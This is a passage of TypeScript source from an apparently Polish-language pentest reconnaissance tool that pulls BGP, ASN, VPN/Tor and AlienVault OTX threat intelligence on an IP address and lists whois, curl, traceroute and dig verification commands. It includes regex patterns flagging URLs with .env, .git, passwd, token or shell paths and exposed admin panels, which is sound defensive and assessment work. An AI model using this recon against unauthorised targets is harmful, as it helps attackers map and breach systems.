      const lastE = facts.bgpOriginTimeline.map(e => e.end).filter(Boolean).sort().slice(-1)[0];
      concl.push(`ℹ️ Chronologia: ${periods} okresów ogłaszania${firstS ? ` od ${firstS.slice(0, 10)}` : ""}${lastE ? ` (ostatni wpis zakończony ${lastE.slice(0, 10)})` : ""} — przerwy mogą być maintenance/withdraw, a zmiany originu migracją; porównaj z historią zmian poniżej.`);
    }
    if (!concl.length) concl.push("Brak wystarczających danych BGP do wniosków — sprawdź whois, bgp.he.net i traceroute z kilku lokalizacji.");
    rows.push({ k: "🧭 Wnioski dla pentestera (BGP: MOAS / origin / prepending / widoczność / RPKI)", v: concl.join("\n") });
    const hostB = facts.hostname || ip;
    const prefixOrIp = hd?.resource || resource || ip;
    const verify = [
      `whois ${ip} | grep -iE 'origin|route|netname|descr|org|country' · whois -h whois.radb.net ${prefixOrIp}`,
      `curl -sk 'https://stat.ripe.net/data/prefix-overview/data.json?resource=${encodeURIComponent(ip)}' | head -c 800`,
      `curl -sk 'https://stat.ripe.net/data/routing-status/data.json?resource=${encodeURIComponent(ip)}' | head -c 800`,
      `curl -sk 'https://stat.ripe.net/data/looking-glass/data.json?resource=${encodeURIComponent(ip)}' | head -c 1200`,
      `traceroute -n -w 2 -q 1 ${ip} · mtr -rwc 3 ${ip} (tylko w RoE; bez floodingu)`,
      `https://bgp.he.net/ip/${encodeURIComponent(ip)} · https://bgp.tools/ip/${encodeURIComponent(ip)} · https://stat.ripe.net/${encodeURIComponent(ip)}`,
      `Dla prefiksu ${prefixOrIp}: https://bgp.he.net/${encodeURIComponent(prefixOrIp)} · https://bgp.tools/prefix/${encodeURIComponent(prefixOrIp)} (porównaj originy i AS-path z różnych collectorów)`,
    ];
    if (histOrigins.length > 1) verify.push(`Porównanie originów: whois -h whois.radb.net '${histOrigins.map(o => `-i origin ${o}`).join(" ")}' | head -n 80 — sprawdź, które prefiksy należą do których originów.`);
    if (hostB && hostB !== ip) verify.push(`DNS: dig +short A ${hostB} · dig +short AAAA ${hostB} · dig +short CNAME ${hostB} — potwierdź, że host nadal wskazuje na ${ip}/prefiks.`);
    rows.push({ k: "⌨️ Weryfikacja routingu na żywo (whois / RIPEstat / bgp.he.net / traceroute)", v: verify.join("\n") + "\nWyniki z RIS to obserwacje wielu kolektorów, a nie gwarancja stanu w każdym AS; jako dowód do raportu załącz zrzut z bgp.he.net/bgp.tools oraz wynik whois z datą." });
  }
  if (facts.bgpPaths || facts.bgpUpstreams || facts.bgpRecent || facts.bgpVisibility) {
    const links = [
      linkHtml(`https://stat.ripe.net/${encodeURIComponent(ip)}`, "RIPEstat — pełny raport"),
      linkHtml(`https://bgp.tools/ip/${encodeURIComponent(ip)}`, "bgp.tools"),
      linkHtml(`https://bgp.he.net/ip/${encodeURIComponent(ip)}`, "Hurricane Electric BGP"),
    ];
    rows.push({ k: "Linki BGP", v: links.join(" · "), html: true });
  }
  if (!rows.length) return;
  rows.push({ k: "Interpretacja", v: "Dane pochodzą z RIS/RIPEstat i pokazują historię obserwacji BGP, nie bieżący stan w każdym punkcie sieci. Wiele originów (MOAS) lub zmiany originu mogą być normalne (migracje, anycast), ale bywają też objawem błędnej konfiguracji lub przejęcia trasy." });
  out.push({ title: "🛰️ RIPEstat — historia routingu BGP", rows });
}
async function addBgpViewIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const d = await getJson(`https://api.bgpview.io/ip/${encodeURIComponent(ip)}`);
  if (!d || d.status !== "ok" || !d.data) return;
  const prefixes = d.data.prefixes || [];
  if (!prefixes.length) return;
  const p = prefixes[0];
  if (p.asn?.asn) voteAsn(facts, p.asn.asn);
  if (p.asn?.description) setIfEmpty(facts, "asnName", p.asn.description);
  if (p.prefix) setIfEmpty(facts, "prefix", p.prefix);
  const rir = d.data.rir_allocation?.rir_name;
  if (rir) setIfEmpty(facts, "rir", String(rir).toUpperCase());
  const rows: Row[] = [
    { k: "Prefix", v: p.prefix || "—" },
    { k: "Nazwa prefixu", v: p.description || "—" },
    { k: "ASN", v: p.asn?.asn ? `AS${p.asn.asn} ${p.asn.name || ""} ${p.asn.description || ""}`.trim() : "—" },
    { k: "RIR", v: rir || "—" },
    { k: "Alokacja RIR", v: d.data.rir_allocation ? `${d.data.rir_allocation.prefix || ""} ${d.data.rir_allocation.date_allocated || ""}`.trim() : "—" },
    { k: "Liczba prefiksów", v: `${prefixes.length}` },
  ];
  if (p.asn?.asn) {
    const [up, ixs] = await Promise.all([
      getJson(`https://api.bgpview.io/asn/${p.asn.asn}/upstreams`),
      getJson(`https://api.bgpview.io/asn/${p.asn.asn}/ixs`),
    ]);
    const v4 = up?.data?.ipv4_upstreams || [];
    const v6 = up?.data?.ipv6_upstreams || [];
    if (v4.length) rows.push({ k: "Upstreams v4", v: v4.slice(0, 10).map((u: any) => `AS${u.asn} (${u.name || u.description || ""})`).join(", ") });
    if (v6.length) rows.push({ k: "Upstreams v6", v: v6.slice(0, 8).map((u: any) => `AS${u.asn} (${u.name || u.description || ""})`).join(", ") });
    const ixList = ixs?.data || ixs?.data?.ixs || [];
    const list = Array.isArray(ixList) ? ixList : (ixs?.data?.ixs || []);
    if (list.length) {
      rows.push({ k: "IX", v: list.slice(0, 12).map((i: any) => i.name).filter(Boolean).join(", ") });
      if (facts.peeringIx === undefined) facts.peeringIx = list.length;
    }
  }
  out.push({ title: "🛰️ BGPView — prefix / upstreams / IX", rows });
}
async function addIpQueryIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const d = await getJson(`https://api.ipquery.io/${encodeURIComponent(ip)}`);
  if (!d) return;
  const risk = d.risk || {};
  const flags: string[] = [];
  if (risk.is_vpn) flags.push("VPN");
  if (risk.is_tor) flags.push("Tor");
  if (risk.is_proxy) flags.push("Proxy");
  if (risk.is_datacenter) flags.push("Datacenter");
  if (risk.is_mobile) flags.push("Mobile");
  if (flags.length) addRisk(facts, ...flags);
  if (typeof risk.risk_score === "number") facts.riskScore = Math.max(facts.riskScore || 0, risk.risk_score);
  if (d.isp?.asn) voteAsn(facts, d.isp.asn);
  voteCountry(facts, d.location?.country_code, d.location?.country);
  voteCity(facts, d.location?.city);
  out.push({ title: "🛡️ IPQuery — ryzyko / sieć", rows: [
    { k: "ISP", v: d.isp?.isp || d.isp?.org || "—" },
    { k: "ASN", v: dash(d.isp?.asn) },
    { k: "Kraj / miasto", v: [d.location?.country, d.location?.city].filter(Boolean).join(", ") || "—" },
    { k: "VPN", v: String(!!risk.is_vpn) },
    { k: "Tor", v: String(!!risk.is_tor) },
    { k: "Proxy", v: String(!!risk.is_proxy) },
    { k: "Datacenter", v: String(!!risk.is_datacenter) },
    { k: "Mobile", v: String(!!risk.is_mobile) },
    { k: "Risk score", v: String(risk.risk_score ?? "—") },
  ]});
}
function otxPulseSummary(pulses: any[], limit = 10): { lines: string[]; meta: OtxPulseMeta[]; tags: string[]; malware: string[]; adversaries: string[]; attackIds: string[]; typeCounts: Record<string, number>; firstSeen?: string; lastSeen?: string } {
  const tags = new Set<string>();
  const malware = new Set<string>();
  const adversaries = new Set<string>();
  const attackIds = new Set<string>();
  const typeCounts: Record<string, number> = {};
  let firstSeen = "", lastSeen = "";
  const sorted = pulses.slice().sort((a: any, b: any) => String(b.modified || "").localeCompare(String(a.modified || "")));
  for (const p of pulses) {
    const created = asStr(p.created), modified = asStr(p.modified);
    if (created && (!firstSeen || created < firstSeen)) firstSeen = created;
    if (modified && (!lastSeen || modified > lastSeen)) lastSeen = modified;
    if (p.indicator_type_counts && typeof p.indicator_type_counts === "object") {
      for (const [key, value] of Object.entries(p.indicator_type_counts)) {
        const n = Number(value);
        if (Number.isFinite(n)) typeCounts[key] = (typeCounts[key] || 0) + n;
      }
    }
  }
  const meta: OtxPulseMeta[] = sorted.slice(0, limit).map((p: any) => {
    const pulseTags: string[] = (Array.isArray(p.tags) ? p.tags : []).map(String).filter(Boolean);
    const fams: string[] = Array.isArray(p.malware_families) ? p.malware_families.map(String).filter(Boolean) : [];
    const adv = Array.isArray(p.adversary) ? p.adversary.map(String).filter(Boolean).join(", ") : asStr(p.adversary);
    const countries = Array.isArray(p.targeted_countries) ? p.targeted_countries.map(String).filter(Boolean) : [];
    const pulseAttack: string[] = Array.isArray(p.attack_ids)
      ? p.attack_ids.map((a: any) => {
        const id = asStr(a?.id) || asStr(a?.attack_id) || (typeof a === "string" ? a : "");
        const name = asStr(a?.name);
        return id ? `${id}${name ? ` ${name}` : ""}` : "";
      }).filter(Boolean)
      : [];
    pulseTags.forEach(t => tags.add(t));
    fams.forEach(f => malware.add(f));
    if (adv) adversaries.add(adv);
    pulseAttack.forEach(a => attackIds.add(a));
    return {
      id: asStr(p.id), name: asStr(p.name) || "Pulse bez nazwy", author: asStr(p.author_name) || asStr(p.author), modified: asStr(p.modified), created: asStr(p.created),
      tags: pulseTags, adversary: adv, malware: fams, tlp: asStr(p.tlp ?? p.TLP), countries, attackIds: pulseAttack,
      iocs: asNum(p.indicator_count), description: asStr(p.description),
    };
  });
  const lines = meta.map(p => {
    const bits = [
      p.author && `autor: ${p.author}`,
      p.modified && `aktualizacja: ${p.modified.slice(0, 10)}`,
      p.created && `utworzony: ${p.created.slice(0, 10)}`,
      p.tlp && `TLP:${p.tlp}`,
      p.iocs != null && `IOC: ${p.iocs}`,
      p.adversary && `adversary: ${p.adversary}`,
      p.malware.length && `malware: ${p.malware.join(", ")}`,
      p.countries.length && `kraje: ${p.countries.slice(0, 5).join(", ")}`,
      p.attackIds?.length && `ATT&CK: ${p.attackIds.slice(0, 4).join(", ")}`,
      p.tags.length && `tagi: ${p.tags.slice(0, 8).join(", ")}`,
    ].filter(Boolean).join(" · ");
    return `• ${p.name}${bits ? ` (${bits})` : ""}${p.description ? `\n  ${p.description.replace(/\s+/g, " ").slice(0, 260)}` : ""}`;
  });
  return { lines, meta, tags: Array.from(tags), malware: Array.from(malware), adversaries: Array.from(adversaries), attackIds: Array.from(attackIds), typeCounts, firstSeen: firstSeen || undefined, lastSeen: lastSeen || undefined };
}
function otxPulseLinks(meta: OtxPulseMeta[]): Row | null {
  const links = meta.filter(p => p.id).slice(0, 12).map(p => linkHtml(`https://otx.alienvault.com/pulse/${encodeURIComponent(p.id!)}`, p.name.slice(0, 90)));
  return links.length ? { k: "Pulsy — linki", v: links.join(" · "), html: true } : null;
}
function parseOtxWhois(raw: unknown): Row[] {
  if (raw == null) return [];
  const rows: Row[] = [];
  const text = typeof raw === "string" ? raw : JSON.stringify(raw);
  const patterns: Array<[RegExp, string]> = [
    [/Registrar:\s*(.+)/i, "Rejestrator"],
    [/Creation Date:\s*(.+)/i, "Utworzona"],
    [/Updated Date:\s*(.+)/i, "Aktualizacja"],
    [/(?:Registry Expiry|Registrar Registration Expiration) Date:\s*(.+)/i, "Wygasa"],
    [/Registrant Organization:\s*(.+)/i, "Organizacja"],
    [/Registrant Country:\s*(.+)/i, "Kraj"],
    [/Name Server:\s*(.+)/gi, "Nameserver"],
    [/DNSSEC:\s*(.+)/i, "DNSSEC"],
    [/Domain Status:\s*(.+)/i, "Status"],
  ];
  for (const [re, label] of patterns) {
    if (re.global) {
      const values = Array.from(text.matchAll(re)).map(m => m[1].trim()).filter(Boolean);
      if (values.length) rows.push({ k: label, v: uniq(values).join(", ") });
    } else {
      const m = re.exec(text);
      if (m?.[1]) rows.push({ k: label, v: m[1].trim().slice(0, 240) });
    }
  }
  return rows;
}
function otxUrlRows(urlList: any[], limit = 12): Row[] {
  if (!Array.isArray(urlList) || !urlList.length) return [];
  const sorted = urlList.slice().sort((a: any, b: any) => String(b.date || "").localeCompare(String(a.date || "")));
  const lines = sorted.slice(0, limit).map((u: any) => {
    const bits = [asStr(u.date)?.slice(0, 10), u.httpcode && `HTTP ${u.httpcode}`, asStr(u.result)].filter(Boolean).join(" · ");
    return `${asStr(u.url) || "(brak URL)"}${bits ? ` (${bits})` : ""}`;
  });
  return [{ k: "URL-e widziane przez OTX", v: lines.join("\n") }];
}
function otxPassiveRows(entries: any[], limit = 20): Row[] {
  if (!Array.isArray(entries) || !entries.length) return [];
  const lines = entries.slice(0, limit).map((e: any) => {
    const host = asStr(e.hostname), addr = asStr(e.address), type = asStr(e.record_type);
    const first = asStr(e.first)?.slice(0, 10), last = asStr(e.last)?.slice(0, 10);
    return [host || "?", type && `typ ${type}`, addr && `→ ${addr}`, first && `od ${first}`, last && `do ${last}`].filter(Boolean).join(" ");
  });
  return [{ k: "Passive DNS (OTX)", v: lines.join("\n") + (entries.length > limit ? `\n… (+${entries.length - limit})` : "") }];
}
function otxPassiveSummary(entries: any[], hostSuffix?: string): { total: number; hosts: number; addresses: number; types: Record<string, number>; first?: string; last?: string; topHosts: string[]; topIps: string[]; relatedHosts: string[] } {
  const typeCounts: Record<string, number> = {};
  const hostCounts = new Map<string, number>();
  const ipCounts = new Map<string, number>();
  let first = "", last = "";
  const suffix = hostSuffix?.toLowerCase();
  for (const e of entries) {
    const host = asStr(e.hostname)?.toLowerCase().replace(/\.$/, "");
    const addr = asStr(e.address)?.trim();
    const type = asStr(e.record_type)?.toUpperCase() || "?";
    typeCounts[type] = (typeCounts[type] || 0) + 1;
    if (host) hostCounts.set(host, (hostCounts.get(host) || 0) + 1);
    if (addr) ipCounts.set(addr, (ipCounts.get(addr) || 0) + 1);
    const start = asStr(e.first), end = asStr(e.last);
    if (start && (!first || start < first)) first = start;
    if (end && (!last || end > last)) last = end;
  }
  const related = suffix ? Array.from(hostCounts.keys()).filter(h => h === suffix || h.endsWith(`.${suffix}`)) : [];
  return {
    total: entries.length,
    hosts: hostCounts.size,
    addresses: ipCounts.size,
    types: typeCounts,
    first: first || undefined,
    last: last || undefined,
    topHosts: Array.from(hostCounts.entries()).sort((a, b) => b[1] - a[1]).slice(0, 12).map(([h, n]) => `${h} (${n}×)`),
    topIps: Array.from(ipCounts.entries()).sort((a, b) => b[1] - a[1]).slice(0, 12).map(([h, n]) => `${h} (${n}×)`),
    relatedHosts: related.sort(),
  };
}
function otxUrlInsights(urlList: any[]): { total: number; hosts: string[]; schemes: Record<string, number>; statuses: Record<string, number>; suspicious: string[]; extensions: Record<string, number>; earliest?: string; latest?: string } {
  const hosts = new Set<string>();
  const schemes: Record<string, number> = {};
  const statuses: Record<string, number> = {};
  const extensions: Record<string, number> = {};
  const suspicious: string[] = [];
  let earliest = "", latest = "";
  const riskyPath = /(?:login|signin|admin|wp-login|phpmyadmin|\.env|\.git|backup|config|upload|shell|cmd|passwd|token|api[-_]?key|base64|\.exe|\.dll|\.scr|\.bat|\.ps1|\.zip|\.rar|\.7z|\.apk|\.jar|\.docm|\.xlsm)/i;
  for (const u of urlList) {
    const raw = asStr(u.url) || "";
    const date = asStr(u.date) || "";
    if (date && (!earliest || date < earliest)) earliest = date;
    if (date && (!latest || date > latest)) latest = date;
    let url: URL | undefined;
    try { if (raw) url = new URL(raw); } catch { /* ignore malformed */ }
    if (url) {
      hosts.add(url.hostname.toLowerCase());
      schemes[url.protocol.replace(":", "")] = (schemes[url.protocol.replace(":", "")] || 0) + 1;
      const ext = /\.([a-z0-9]{2,8})$/i.exec(url.pathname)?.[1]?.toLowerCase();
      if (ext) extensions[ext] = (extensions[ext] || 0) + 1;
      if (riskyPath.test(url.pathname + url.search) && suspicious.length < 25) suspicious.push(raw.slice(0, 240));
    }
    const code = String(u.httpcode ?? u.http_code ?? "").trim();
    if (code) statuses[code] = (statuses[code] || 0) + 1;
    const result = asStr(u.result);
    if (result && result !== "-" && suspicious.length < 25 && /malware|phish|exploit|scan|attack|compromis/i.test(result)) suspicious.push(`${raw.slice(0, 200)} — ${result}`);
  }
  return { total: urlList.length, hosts: Array.from(hosts), schemes, statuses, suspicious: uniq(suspicious), extensions, earliest: earliest || undefined, latest: latest || undefined };
}
function otxMalwareLines(data: any[], limit = 15): string[] {
  return data.slice(0, limit).map((r: any) => {
    const hash = String(r.hash || "").trim();
    const detections = Array.isArray(r.detections) ? r.detections.map(String).filter(Boolean) : [];
    const fileType = asStr(r.file_type) || asStr(r.filetype) || asStr(r.type);
    const firstSeen = asStr(r.first_seen) || asStr(r.date);
    const size = asNum(r.file_size) ?? asNum(r.size);
    const bits = [
      hash ? `${hash.slice(0, 32)}${hash.length > 32 ? "…" : ""}` : "(brak hash)",
      fileType && `typ: ${fileType}`,
      size !== undefined && `rozmiar: ${size} B`,
      detections.length && `detekcje: ${detections.slice(0, 5).join(", ")}${detections.length > 5 ? ` (+${detections.length - 5})` : ""}`,
      firstSeen && `pierwsze: ${firstSeen.slice(0, 10)}`,
    ].filter(Boolean);
    return bits.join(" · ");
  });
}
function otxPulseAggregates(meta: OtxPulseMeta[]): { authors: string[]; countries: string[]; industries: string[]; tlps: string[] } {
  const authors = uniq(meta.map(p => p.author).filter(Boolean) as string[]);
  const countries = uniq(meta.flatMap(p => p.countries));
  const industries = uniq(meta.flatMap((p: any) => Array.isArray(p.industries) ? p.industries.map(String) : p.industry ? [String(p.industry)] : []));
  const tlps = uniq(meta.map(p => p.tlp).filter(Boolean) as string[]);
  return { authors, countries, industries, tlps };
}
function otxCountList(values: string[], limit = 12): string {
  const counts = new Map<string, number>();
  for (const value of values) counts.set(value, (counts.get(value) || 0) + 1);
  return Array.from(counts.entries()).sort((a, b) => b[1] - a[1] || a[0].localeCompare(b[0])).slice(0, limit).map(([v, n]) => `${v} (${n}×)`).join(" · ");
}
function otxPulseActivity(meta: OtxPulseMeta[]): string {
  const months = new Map<string, number>();
  for (const p of meta) {
    const date = p.created || p.modified;
    if (!date) continue;
    const month = date.slice(0, 7);
    if (/^\d{4}-\d{2}$/.test(month)) months.set(month, (months.get(month) || 0) + 1);
  }
  return Array.from(months.entries()).sort((a, b) => b[0].localeCompare(a[0])).slice(0, 18).map(([m, n]) => `${m}: ${n}`).join(" · ");
}
function otxReferenceSummary(refs: unknown[]): { hosts: string[]; urls: string[]; social: string[] } {
  const hostCounts = new Map<string, number>();
  const urls: string[] = [];
  const social: string[] = [];
  const socialRe = /(?:^|\.)(?:twitter\.com|x\.com|github\.com|pastebin\.com|medium\.com|reddit\.com|linkedin\.com|facebook\.com|youtube\.com|t\.me|telegram\.me|blogspot\.com|wordpress\.com)$/i;
  for (const raw of refs) {
    const url = asStr(raw);
    if (!url || !/^https?:\/\//i.test(url)) continue;
    try {
      const host = new URL(url).hostname.toLowerCase();
      hostCounts.set(host, (hostCounts.get(host) || 0) + 1);
      if (socialRe.test(host)) social.push(url);
      if (urls.length < 25) urls.push(url);
    } catch { /* malformed */ }
  }
  return {
    hosts: Array.from(hostCounts.entries()).sort((a, b) => b[1] - a[1]).slice(0, 20).map(([h, n]) => `${h} (${n}×)`),
    urls: uniq(urls),
    social: uniq(social),
  };
}
function parseOtxHttpScans(raw: any): OtxHttpEntry[] {
  const data = Array.isArray(raw?.data) ? raw.data : [];
  const map = new Map<string, OtxHttpEntry>();
  const hostPattern = /^(?:\*\.)?(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,63}$/i;
  for (const item of data) {
    const key = String(item?.key || "").trim();
    const match = /^(\d{1,5})\s+(.+)$/.exec(key);
    if (!match) continue;
    const port = match[1];
    const kind = match[2].toLowerCase().replace(/\s+/g, " ").trim();
    const value = String(item?.value || "");
    const entry = map.get(port) || { port };
    if (kind === "header") {
      entry.status = /^HTTP\/[\d.]+\s+(\d{3})/i.exec(value)?.[1];
      entry.server = /^server:\s*(.+)$/im.exec(value)?.[1]?.trim();
      entry.poweredBy = /^x-powered-by:\s*(.+)$/im.exec(value)?.[1]?.trim();
      entry.location = /^location:\s*(.+)$/im.exec(value)?.[1]?.trim();
    } else if (kind === "title") {
      entry.title = value.replace(/\s+/g, " ").trim().slice(0, 200) || undefined;
    } else if (kind.includes("subjectaltname")) {
      const names = value.split(/[\s,]+/).map(s => s.trim().toLowerCase().replace(/\.$/, "")).filter(s => hostPattern.test(s));
      entry.certNames = uniq([...(entry.certNames || []), ...names]);
    } else if (kind === "a_domains" || kind === "a domains") {
      const names = value.split(/[\s,]+/).map(s => s.trim().toLowerCase().replace(/\.$/, "")).filter(s => hostPattern.test(s));
      entry.aDomains = uniq([...(entry.aDomains || []), ...names]);
    } else if (kind === "body") {
      const hints: Array<[RegExp, string]> = [
        [/phpinfo\(\)/i, "phpinfo() — ujawnione informacje o PHP"], [/index of \//i, "otwarty listing katalogu"],
        [/phpmyadmin/i, "phpMyAdmin"], [/adminer/i, "Adminer"], [/swagger|openapi/i, "Swagger/OpenAPI"],
        [/graphql/i, "GraphQL"], [/wp-admin|wp-content/i, "WordPress"], [/manager\/html/i, "Tomcat Manager"],
        [/server-status/i, "Apache server-status"], [/actuator/i, "Spring Boot Actuator"], [/jenkins/i, "Jenkins"],
        [/gitlab/i, "GitLab"], [/kibana/i, "Kibana"], [/grafana/i, "Grafana"], [/elasticsearch|_cat\/indices/i, "Elasticsearch"],
        [/stack trace|fatal error|sql syntax|warning: mysql/i, "błąd ujawniający szczegóły implementacji"],
        [/debug|traceback/i, "tryb debug / traceback"],
      ];
      entry.bodyHints = uniq(hints.filter(([re]) => re.test(value)).map(([, label]) => label));
    }
    map.set(port, entry);
  }
  return Array.from(map.values()).sort((a, b) => Number(a.port) - Number(b.port));
}
function otxHttpRows(entries: OtxHttpEntry[], limit = 12): Row[] {
  if (!entries.length) return [];
  const lines = entries.slice(0, limit).map(entry => {
    const bits = [
      entry.status && `HTTP ${entry.status}`,
      entry.title && `„${entry.title}”`,
      entry.server && `server: ${entry.server}`,
      entry.poweredBy && `x-powered-by: ${entry.poweredBy}`,
      entry.location && `→ ${entry.location}`,
    ].filter(Boolean);
    const hosts = uniq([...(entry.aDomains || []), ...(entry.certNames || [])]);
    const hostInfo = hosts.length ? ` · hosty: ${hosts.slice(0, 8).join(", ")}${hosts.length > 8 ? ` … (+${hosts.length - 8})` : ""}` : "";
    const hints = entry.bodyHints?.length ? ` · ⚠️ ${entry.bodyHints.join(", ")}` : "";
    return `:${entry.port} ${bits.join(" · ") || "brak metadanych"}${hostInfo}${hints}`;
  });
  return [{ k: "Historia HTTP (OTX)", v: lines.join("\n") }];
}
function applyOtxHttpIntel(entries: OtxHttpEntry[], facts: Facts): void {
  if (!entries.length) return;
  facts.otxHttp = entries;
  facts.otxHttpCount = entries.length;
  const base = facts.baseDomain || (facts.hostname ? baseDomainOf(facts.hostname) : "");
  for (const entry of entries) {
    if (entry.server) {
      for (const product of matchProductVersion(entry.server)) addTech(facts, { name: product.name, version: product.version, category: "Serwer WWW", source: "OTX · historyczny nagłówek HTTP" });
      const name = entry.server.split(/[\s(]/)[0];
      if (name) addTech(facts, { name, version: extractVersion(entry.server), category: "Serwer WWW", source: "OTX · historyczny nagłówek HTTP" });
    }
    if (entry.poweredBy) {
      for (const product of matchProductVersion(entry.poweredBy)) addTech(facts, { name: product.name, version: product.version, category: "Nagłówek HTTP", source: "OTX · historyczny X-Powered-By" });
    }
    const hosts = uniq([...(entry.aDomains || []), ...(entry.certNames || [])]);
    if (base) {
      const related = hosts.filter(h => h === base || h.endsWith(`.${base}`));
      if (related.length) facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, related);
    }
    if (entry.bodyHints?.length) addRisk(facts, ...entry.bodyHints.slice(0, 3).map(hint => `OTX HTTP: ${hint}`));
  }
}
async function addOtxIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const kind = ip.includes(":") ? "IPv6" : "IPv4";
  const base = `https://otx.alienvault.com/api/v1/indicators/${kind}/${encodeURIComponent(ip)}`;
  // Endpoint publiczny bez klucza API (OTX general/malware). Endpointy passive_dns/url_list mogą wymagać auth — próbujemy i pomijamy przy 403.
  const d = await getJson(`${base}/general`);
  if (!d) return;
  const pi = d.pulse_info || {};
  const pulses: any[] = Array.isArray(pi.pulses) ? pi.pulses : [];
  const count = typeof pi.count === "number" ? pi.count : pulses.length;
  facts.otxPulses = count;
  if (typeof d.reputation === "number") facts.otxReputation = d.reputation;
  const validationRaw: any[] = Array.isArray(d.validation) ? d.validation : [];
  const validation = validationRaw.map((v: any) => {
    const msg = asStr(v?.message) || asStr(v?.name) || (typeof v === "string" ? v : "");
    const src = asStr(v?.source);
    return msg ? `${src ? `[${src}] ` : ""}${msg}` : "";
  }).filter(Boolean);
  for (const msg of validation) if (/tor/i.test(msg)) addRisk(facts, "Tor");
  const related = pi.related?.other || {};
  const summary = otxPulseSummary(pulses, 10);
  const relatedTags = (related.tags || []).map(String).filter(Boolean);
  const tags = uniq([...summary.tags, ...relatedTags]);
  const malwareFamilies = uniq([...summary.malware, ...(related.malware_families || []).map(String)]);
  const adversaries = uniq([...summary.adversaries, ...(related.adversary || []).map(String)]);
  const industries = (related.industries || []).map(String);
  const agg = otxPulseAggregates(summary.meta);
  const countries = uniq([...agg.countries, ...((related.targeted_countries || []).map(String) as string[]), ...((related.countries || []).map(String) as string[])]);
  const allAuthors = uniq([...agg.authors, ...((related.authors || []).map(String) as string[])]);
  const mergedIndustries = uniq([...agg.industries, ...industries]);
  facts.otxTags = tags.slice(0, 40);
  facts.otxMalware = malwareFamilies;
  facts.otxAdversaries = adversaries;
  facts.otxPulseDetails = summary.meta;
  facts.otxTypeCounts = summary.typeCounts;
  facts.otxAuthors = uniq([...(facts.otxAuthors || []), ...allAuthors]);
  facts.otxCountries = uniq([...(facts.otxCountries || []), ...countries]);
  facts.otxIndustries = uniq([...(facts.otxIndustries || []), ...mergedIndustries]);
  facts.otxPulseRange = [summary.firstSeen && `od ${summary.firstSeen.slice(0, 10)}`, summary.lastSeen && `do ${summary.lastSeen.slice(0, 10)}`].filter(Boolean).join(" ") || undefined;
  const reputationText = typeof d.reputation === "number"
    ? `${d.reputation} · skala OTX (wartość dodatnia/ujemna zależy od społeczności, nie jest werdyktem)`
    : "brak wyniku · OTX nie podał oceny";
  const rows: Row[] = [
    { k: "Adres", v: ip },
    { k: "Reputacja OTX", v: reputationText },
    { k: "Powiązane pulsy", v: `${count} · liczba kolekcji OTX, które wymieniają ten adres` },
    { k: "Walidacja OTX", v: validation.join(" · ") || "brak dodatkowych komunikatów walidacji" },
    { k: "Malware", v: malwareFamilies.join(", ") || "—" },
    { k: "Adwersarze", v: adversaries.join(", ") || "—" },
    { k: "Branże", v: mergedIndustries.join(", ") || "—" },
    { k: "Kraje docelowe (pulsy)", v: countries.join(", ") || "—" },
    { k: "Autorzy pulsów", v: allAuthors.slice(0, 25).join(", ") || "—" },
    { k: "TLP w pulsach", v: agg.tlps.join(", ") || "—" },
    { k: "Tagi", v: tags.slice(0, 40).join(", ") || "—" },
    { k: "Pulsy (najnowsze)", v: summary.lines.join("\n") || "Brak pulse’ów w zwróconym zestawie." },
  ];
  const typeEntries = Object.entries(summary.typeCounts).sort((a, b) => b[1] - a[1]);
  if (typeEntries.length) rows.push({ k: "IOC — typy w pulsach", v: typeEntries.map(([type, n]) => `${type}: ${n.toLocaleString("pl-PL")}`).join(" · ") });
  if (summary.firstSeen || summary.lastSeen) {
    const span: string[] = [];
    if (summary.firstSeen) span.push(`najstarszy pulse: ${summary.firstSeen.slice(0, 10)}`);
    if (summary.lastSeen) span.push(`ostatnia aktualizacja: ${summary.lastSeen.slice(0, 10)}`);
    rows.push({ k: "Pulsy — zakres czasu", v: span.join(" · ") });
  }
  const pulseLinksIp = otxPulseLinks(summary.meta);
  if (pulseLinksIp) rows.push(pulseLinksIp);
  if (summary.attackIds.length) {
    rows.push({ k: "MITRE ATT&CK (pulsy)", v: summary.attackIds.slice(0, 30).join(" · ") + "\nTaktyki/techniki zgłoszone przez autorów pulsów — kontekst, nie potwierdzenie wykorzystania wobec celu." });
    rows.push({ k: "MITRE ATT&CK — co oznaczają techniki z pulsów (opis + test)", v: attackGlossaryLines(summary.attackIds).join("\n") });
  }
  if (summary.meta.length) {
    const activity = otxPulseActivity(summary.meta);
    if (activity) rows.push({ k: "Aktywność pulsów (miesiąc utworzenia)", v: `${activity}\nLiczba najnowszych pulsów wg miesiąca — pokazuje, czy zagrożenie jest świeże, czy historyczne.` });
    const topAuthors = otxCountList(summary.meta.map(p => p.author).filter(Boolean) as string[]);
    if (topAuthors) rows.push({ k: "Najaktywniejsi autorzy pulsów", v: topAuthors });
    const topMalware = otxCountList(summary.meta.flatMap(p => p.malware));
    if (topMalware) rows.push({ k: "Malware — częstość w pulsach", v: topMalware });
    const topAttack = otxCountList(summary.meta.flatMap(p => p.attackIds || []));
    if (topAttack) rows.push({ k: "ATT&CK — częstość w pulsach", v: topAttack });
  }
  const refsRaw: unknown[] = Array.isArray((pi as any).references) ? (pi as any).references : [];
  if (refsRaw.length) {
    const refInfo = otxReferenceSummary(refsRaw);
    const refLines = [
      `${refsRaw.length} referencji w pulsach · ${refInfo.hosts.length} różnych hostów`,
      refInfo.hosts.length ? `Hosty: ${refInfo.hosts.join(" · ")}` : "",
      refInfo.urls.length ? `Przykłady:\n${refInfo.urls.slice(0, 12).map(url => linkHtml(url, url.length > 110 ? `${url.slice(0, 107)}…` : url)).join("\n")}` : "",
    ].filter(Boolean).join("\n");
    rows.push({ k: "Referencje pulsów (źródła)", v: refLines, html: refInfo.urls.length > 0 });
    facts.otxRelated = [
      ...(facts.otxRelated || []),
      ...(refInfo.hosts.length ? [{ label: "referencje — hosty", count: refInfo.hosts.length, sample: refInfo.hosts.slice(0, 8) }] : []),
      ...(summary.attackIds.length ? [{ label: "MITRE ATT&CK", count: summary.attackIds.length, sample: summary.attackIds.slice(0, 8) }] : []),
    ];
  } else if (summary.attackIds.length) {
    facts.otxRelated = [...(facts.otxRelated || []), { label: "MITRE ATT&CK", count: summary.attackIds.length, sample: summary.attackIds.slice(0, 8) }];
  }
  const [malware, passive, urls, httpScans, reputation, geo] = await Promise.all([
